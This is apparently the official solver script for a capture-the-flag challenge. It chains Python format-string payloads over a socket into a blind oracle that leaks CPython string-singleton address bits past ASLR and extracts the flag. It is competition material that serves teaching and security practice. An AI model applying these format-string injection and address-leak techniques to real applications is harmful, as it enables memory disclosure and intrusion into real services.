#!/usr/bin/env python3
"""
Official Solver for "Abyssal Hymn" (LAOS Arena 2026 - Final)
Inspired by jailCTF 2026 'format' & Ninomae Ina'nis - 『Abyssal Hymn』

Exploit Technique:
1. Each ASCII 1-char string `vessel[i]` in CPython 3.12+ is allocated in the
   static `_PyRuntime.static_objects.strings.ascii` array at contiguous 48-byte
   (`0x30`, `sizeof(PyASCIIObject)`) intervals.
2. Evaluating `{0[i].__add__}` converts the 1-char singleton into:
   `<method-wrapper '__add__' of str object at 0x...xxx>`
   whose lowest 12 bits (`& 0xfff`, the last 3 hex digits before `>`) are
   invariant under ASLR/PIE and uniquely identify `ord(vessel[i])`.
3. Chaining `{0[i].__add__}|{0[pos]}|{0.__class__.__basicsize__:...{0}...}`
   substitutes each hex digit into an integer format specifier (`INT_MAX`
   precision threshold `2147483647` for `'0'`-`'9'`, and format types
   `b, c, d, e, f` vs invalid `a` for `'a'`-`'f'`), creating a blind oracle
   over a single TCP connection!
"""

import os
import socket
import subprocess
import sys


class HymnSession:
    def __init__(self, host: str | None = None, port: int | None = None):
        self.sock = None
        self.proc = None
        if host and port:
            self.sock = socket.create_connection((host, port))
            self.rfile = self.sock.makefile("r", encoding="utf-8")
            self.wfile = self.sock.makefile("w", encoding="utf-8")
        else:
            server_path = os.path.join(
                os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
                "remote",
                "server.py",
            )
            self.proc = subprocess.Popen(
                [sys.executable, "-u", server_path],
                stdin=subprocess.PIPE,
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                text=True,
            )
            self.rfile = self.proc.stdout
            self.wfile = self.proc.stdin

    def query(self, *chants: str) -> bool:
        payload = "|".join(chants)
        self.wfile.write(payload + "\n")
        self.wfile.flush()
        while True:
            line = self.rfile.readline()
            if not line:
                raise EOFError("Connection closed unexpectedly")
            if "The Ancient Ones nod in silence..." in line:
                return True
            if "The vessel shatters into the crimson abyss..." in line:
                return False

    def close(self) -> None:
        if self.sock:
            self.sock.close()
        if self.proc:
            self.proc.terminate()
            self.proc.wait()


def find_nibble_base_offset(session: HymnSession) -> int:
    """
    Find the exact length of `<method-wrapper '__add__' of str object at 0x...>`
    so we know where the last 3 hex digits before `>` reside (at len - 4, len - 3, len - 2).
    """
    for length in range(45, 65):
        if not session.query("{0[0].__add__}", f"{{0[{length}]}}"):
            return length - 4
    raise RuntimeError("Could not determine repr length of method-wrapper")


def leak_nibble(session: HymnSession, char_index: int, nibble_pos: int) -> str:
    def f(spec: str) -> bool:
        return session.query(
            f"{{0[{char_index}].__add__}}",
            f"{{0[{nibble_pos}]}}",
            spec,
        )

    if f("{0.__class__.__basicsize__:.2{0}47483648g}"):
        return "0"
    if f("{0.__class__.__basicsize__:.2{0}47483647g}"):
        return "1"
    if f("{0.__class__.__basicsize__:.{0}147483647g}"):
        return "2"
    if f("{0.__class__.__basicsize__:.214748{0}647g}"):
        return "3"
    if f("{0.__class__.__basicsize__:.21{0}7483647g}"):
        return "4"
    if f("{0.__class__.__basicsize__:.2147483{0}48g}"):
        return "5"
    if f("{0.__class__.__basicsize__:.2147483{0}47g}"):
        return "6"
    if f("{0.__class__.__basicsize__:.214{0}483647g}"):
        return "7"
    if f("{0.__class__.__basicsize__:.21474{0}3647g}"):
        return "8"
    if f("{0.__class__.__basicsize__:{0}0}"):
        return "9"

    if f("{0.__class__.__basicsize__:,{0}}"):
        if f("{0.__class__.__basicsize__:.0{0}}"):
            if session.query(
                f"{{0[{char_index}].__add__}}",
                f"{{0[{nibble_pos}]}}",
                "{0.__class__.__basicsize__:.0{0}}",
                "{0[4]}",
            ):
                return "e"
            return "f"
        return "d"
    else:
        if f("{0.__class__.__basicsize__:#{0}}"):
            return "b"
        if f("{0.__class__.__basicsize__:{0}}"):
            return "c"
        return "a"


def leak_12bit_offset(session: HymnSession, char_index: int, base_pos: int) -> int:
    h0 = leak_nibble(session, char_index, base_pos)
    h1 = leak_nibble(session, char_index, base_pos + 1)
    h2 = leak_nibble(session, char_index, base_pos + 2)
    return int(h0 + h1 + h2, 16)


def main() -> None:
    host = sys.argv[1] if len(sys.argv) >= 3 else None
    port = int(sys.argv[2]) if len(sys.argv) >= 3 else None

    session = HymnSession(host, port)
    try:
        base_pos = find_nibble_base_offset(session)
        print(f"[*] Detected hex offset nibbles at indices [{base_pos}..{base_pos + 2}]")

        # Calibrate using known prefix 'LA' ('L'=76 at index 0, 'A'=65 at index 1)
        offset_L = leak_12bit_offset(session, 0, base_pos)
        offset_A = leak_12bit_offset(session, 1, base_pos)
        stride = 48
        for candidate in (32, 40, 48, 56, 64):
            if ((offset_A + (ord("L") - ord("A")) * candidate) & 0xFFF) == offset_L:
                stride = candidate
                break
        print(f"[*] Calibrated 'L'=0x{offset_L:03x}, 'A'=0x{offset_A:03x}, stride={stride} bytes")

        lookup = {}
        for code in range(32, 127):
            addr_12bit = (offset_L + (code - ord("L")) * stride) & 0xFFF
            lookup[addr_12bit] = chr(code)

        flag = "LA"
        idx = 2
        while not flag.endswith("}"):
            addr_12bit = leak_12bit_offset(session, idx, base_pos)
            ch = lookup.get(addr_12bit, "?")
            flag += ch
            print(f"\r[+] Leaking Tome: {flag}", end="", flush=True)
            idx += 1
        print(f"\n[!] Final Flag: {flag}")
    finally:
        session.close()


if __name__ == "__main__":
    main()
